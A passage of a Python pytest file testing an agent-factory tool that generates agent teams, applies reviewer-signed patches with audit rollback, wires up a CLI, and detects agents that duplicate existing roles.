    patch = af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root)
    before = {r: (root / r).read_bytes() for r in REGISTRIES}
    res = af.apply_patch(patch, root, audit=lambda r: ["synthetic audit failure"])
    assert res == {"applied": False, "rolled_back": True, "audit": "FAIL", "errors": ["synthetic audit failure"]}
    assert {r: (root / r).read_bytes() for r in REGISTRIES} == before
    assert not (root / "workflows" / "qa-release-team.yaml").exists()


def test_apply_rolls_back_generated_agent_and_skill_dirs(tmp_path):
    root = make_root(tmp_path)
    req = {"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"], "generator": "gen-user"}
    b, dr = stored(tmp_path, req=req, root=root)
    patch = af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root)
    res = af.apply_patch(patch, root, audit=lambda r: ["nope"])
    assert res["rolled_back"] and not (root / "agents" / "klingon-translation-specialist").exists()
    assert not (root / "skills" / "klingon-translation-practice").exists()


def test_apply_generated_agent_and_skill_passes_real_audit(tmp_path):
    root = make_root(tmp_path)
    req = {"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"], "generator": "gen-user"}
    b, dr = stored(tmp_path, req=req, root=root)
    res = af.promote_and_apply(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root)
    assert res["apply"]["applied"], res["apply"]
    assert "klingon-translation-specialist" in load_bundle(root).agents


def test_apply_refuses_to_overwrite_existing_files(tmp_path):
    root = make_root(tmp_path)
    b, dr = stored(tmp_path, root=root)
    patch = af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root)
    (root / "workflows" / "qa-release-team.yaml").write_text("id: squatter\n", encoding="utf-8")
    with pytest.raises(af.FactoryError, match="overwrite"):
        af.apply_patch(patch, root)


def test_apply_rejects_unsafe_files_in_patch(tmp_path):
    root = make_root(tmp_path)
    patch = {"format": af.load_factory_config(root)["patch_format"], "approved_by": "alice", "approval": {"x": 1},
             "files_to_add": {"config/platform.yaml": "x: 1"}, "registry_entries": {"agents": [], "skills": [], "workflows": []}}
    with pytest.raises(af.FactoryError, match="unsafe"):
        af.apply_patch(patch, root)


def test_audit_root_equals_shabi_audit_on_real_repo():
    from shabi_platform.core import audit
    assert af.audit_root(ROOT) == audit()["errors"]


def test_approval_payload_is_stable_and_hash_bound(base):
    b = gen(example("qa-release-team"), base)
    p1, p2 = af.approval_payload(b), af.approval_payload(b)
    assert p1 == p2 and p1[1]["bundle_hash"] == b["bundle_hash"] and p1[2]["bundle_sha256"] == b["bundle_hash"]


# ------------------------------------------------------------------ CLI wiring
def _parser():
    from shabi_platform import factory_cli
    p = argparse.ArgumentParser()
    sub = p.add_subparsers(dest="cmd", required=True)
    factory_cli.register(sub)
    return p


def test_cli_generate_validate_dry_run_eval_and_history(tmp_path, capsys):
    p = _parser()
    dd = str(tmp_path / "drafts")
    ex = str(ROOT / "examples" / "factory" / "qa-release-team.json")
    for argv, code in ([["factory", "--draft-dir", dd, "generate", "--request-file", ex], 0],
                       [["factory", "--draft-dir", dd, "list"], 0],
                       [["factory", "--draft-dir", dd, "validate", "qa-release-team"], 0],
                       [["factory", "--draft-dir", dd, "dry-run", "qa-release-team"], 0],
                       [["factory", "--draft-dir", dd, "eval", "qa-release-team"], 0],
                       [["factory", "--draft-dir", dd, "history", "qa-release-team"], 0],
                       [["factory", "--draft-dir", dd, "preview", "qa-release-team"], 0]):
        a = p.parse_args(argv)
        assert a.func(a) == code, argv
    out = capsys.readouterr().out
    assert "DRY_RUN" in out and "DETERMINISTIC" in out


def test_cli_promote_without_key_is_refused(tmp_path, capsys, monkeypatch):
    monkeypatch.delenv("SHABI_REVIEWER_KEY_ALICE_REVIEWER", raising=False)
    p = _parser()
    dd = str(tmp_path / "drafts")
    a = p.parse_args(["factory", "--draft-dir", dd, "generate", "--request-file", str(ROOT / "examples" / "factory" / "qa-release-team.json")])
    assert a.func(a) == 0
    a = p.parse_args(["factory", "--draft-dir", dd, "promote", "qa-release-team", "--reviewer", "alice-reviewer", "--token", "x", "--apply-to-registries"])
    assert a.func(a) == 1
    assert "REFUSED" in capsys.readouterr().out
    assert not (ROOT / "workflows" / "qa-release-team.yaml").exists()


def test_cli_model_assisted_reports_not_connected(tmp_path, capsys):
    p = _parser()
    a = p.parse_args(["factory", "--draft-dir", str(tmp_path / "d"), "generate", "--requirement", "Create some team that does some useful work.", "--mode", "MODEL_ASSISTED"])
    assert a.func(a) == 1
    assert "NOT_CONNECTED" in capsys.readouterr().out


# ------------------------------------------------------------------ round 7: semantic duplicate detection (P1-F-03)

REVIEWER_REQ = "regression testing and independent qa review of a release"


def test_semantic_duplicate_reuses_senior_qa_instead_of_dup_qa_specialist(base):
    b = gen({"requirement": REVIEWER_REQ, "capabilities_required": ["dup qa"], "name": "dup-qa-team"}, base)
    rep = b["analysis"]["capability_report"]
    assert rep["generated"] == [] and not any("dup-qa-specialist" in p for p in b["files"])
    assert rep["reused_by_id"] and rep["reused_by_id"][0]["existing_id"] == "senior-qa"
    assert rep["reused_by_id"][0]["method"] == "role-overlap" and rep["reused_by_id"][0]["score"] >= 0.5
    assert "senior-qa" in {s["owner"] for s in b["step_plan"] if s["role"] == "producer"}
    assert af.validate_draft(b, ROOT, base=base)["valid"]


def test_semantic_duplicate_label_is_the_phrase_and_requirement_only(base):
    cfg = af.load_factory_config(ROOT)
    hit = af.find_duplicate(REVIEWER_REQ, REVIEWER_REQ, base, cfg)
    assert hit and hit["existing_id"] == "senior-qa" and hit["kind"] == "agent"
    b = gen({"requirement": REVIEWER_REQ, "name": "phrase-only"}, base)
    assert b["analysis"]["capability_report"]["generated"] == []


def test_semantic_duplicate_is_deterministic(base):
    cfg = af.load_factory_config(ROOT)
    runs = {json.dumps(af.find_duplicate("dup qa", REVIEWER_REQ, base, cfg), sort_keys=True) for _ in range(3)}
    assert len(runs) == 1
    h1 = gen({"requirement": REVIEWER_REQ, "capabilities_required": ["dup qa"], "name": "det"}, base)["bundle_hash"]
    h2 = gen({"requirement": REVIEWER_REQ, "capabilities_required": ["dup qa"], "name": "det"}, base)["bundle_hash"]
    assert h1 == h2


def test_semantic_duplicate_true_negative_still_generates(base):
    cfg = af.load_factory_config(ROOT)
    assert af.find_duplicate("Klingon translation", "Create a team for translating Klingon poetry with review.", base, cfg) is None
    b = gen({"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"]}, base)
    assert [g["agent_id"] for g in b["analysis"]["capability_report"]["generated"]] == ["klingon-translation-specialist"]


def test_semantic_duplicate_threshold_and_synonyms_come_from_config(base):
    cfg = copy.deepcopy(af.load_factory_config(ROOT))
    cfg["duplicate_detection"]["min_label_coverage"] = 1.1
    cfg["duplicate_detection"]["min_partial_coverage"] = 1.1
    assert af.find_duplicate("dup qa", REVIEWER_REQ, base, cfg) is None  # thresholds are data
    cfg = copy.deepcopy(af.load_factory_config(ROOT))
    cfg["duplicate_detection"]["synonyms"] = {}
    cfg["duplicate_detection"]["min_context_shared"] = 60
    assert af.find_duplicate("dup qa", REVIEWER_REQ, base, cfg) is None
    cfg["duplicate_detection"]["enabled"] = False
    assert af.find_duplicate("dup qa", REVIEWER_REQ, base, cfg) is None


# ------------------------------------------------------------------ round 11: capability/role-overlap duplicates (P1-F-03)

# Requests below were NOT used to tune the detector (it is registry/config driven); they describe roles that already exist.
EXISTING_ROLE_PHRASES = [
    ("qa tester", "senior-qa"), ("code reviewer", "senior-qa"), ("regression test analyst", "senior-qa"),
    ("release engineer", "release-manager"), ("version and changelog owner", "release-manager"),
    ("docs writer", "technical-documentation"), ("readme author", "technical-documentation"),
    ("security auditor", "security"), ("threat review analyst", "security"),
    ("mobile qa tester", "mobile-qa"),
]


@pytest.mark.parametrize("phrase,existing", EXISTING_ROLE_PHRASES)
def test_role_phrase_is_detected_as_duplicate_of_existing_agent(base, phrase, existing):
    cfg = af.load_factory_config(ROOT)
    hit = af.find_duplicate(phrase, f"We need a {phrase} for the project.", base, cfg)
    assert hit and hit["kind"] == "agent" and hit["existing_id"] == existing and hit["method"] == "role-overlap"


@pytest.mark.parametrize("phrase,existing", EXISTING_ROLE_PHRASES)
def test_factory_never_generates_a_duplicate_agent_for_an_existing_role(base, phrase, existing):
    b = gen({"requirement": f"Create a team where a {phrase} handles the work.", "capabilities_required": [phrase], "name": "role-dup"}, base)
    slug = "-".join(phrase.split())
    gen_ids = b["analysis"]["dependencies"]["generated_agents"] + b["analysis"]["dependencies"]["generated_skills"]
    assert not any(slug in g for g in gen_ids), gen_ids
    assert slug + "-specialist" not in b["files"].__repr__()


def test_privileged_role_overlap_is_reported_not_silently_reused(base):
    b = gen({"requirement": "Create a team where a docs writer handles the work.", "capabilities_required": ["docs writer"], "name": "docs-writer-team"}, base)
    rep = b["analysis"]["capability_report"]
    assert rep["generated"] == []
    hit = rep["reused_by_id"][0]
    assert hit["blocked_privileged"] is True and hit["existing_id"] == "technical-documentation"
    assert any(c["kind"] == "duplicate_responsibility_privileged" and c["capability"] == "docs writer" for c in rep["conflicts"])
    assert "technical-documentation" not in {s["owner"] for s in b["step_plan"] if s["role"] == "producer"}


@pytest.mark.parametrize("phrase", ["Klingon translation", "tax advisor", "marketing copywriter", "sommelier", "underwater welding inspector"])
def test_genuinely_new_roles_are_not_flagged_as_duplicates(base, phrase):
    cfg = af.load_factory_config(ROOT)
    assert af.find_duplicate(phrase, f"We need a {phrase}.", base, cfg) is None


def test_role_words_alone_never_match(base):
    cfg = af.load_factory_config(ROOT)
    assert af.find_duplicate("senior engineer manager", "senior engineer manager lead", base, cfg) is None


def test_role_overlap_is_not_token_jaccard(base):
    """A long, noisy requirement whose Jaccard against any entry would be tiny still matches by coverage of the role phrase."""
    cfg = af.load_factory_config(ROOT)
    noisy = "a very long description about onboarding new colleagues, budgets, offices and many other unrelated topics around a qa tester"
    hit = af.find_duplicate("qa tester", noisy, base, cfg)
    assert hit and hit["existing_id"] == "senior-qa"
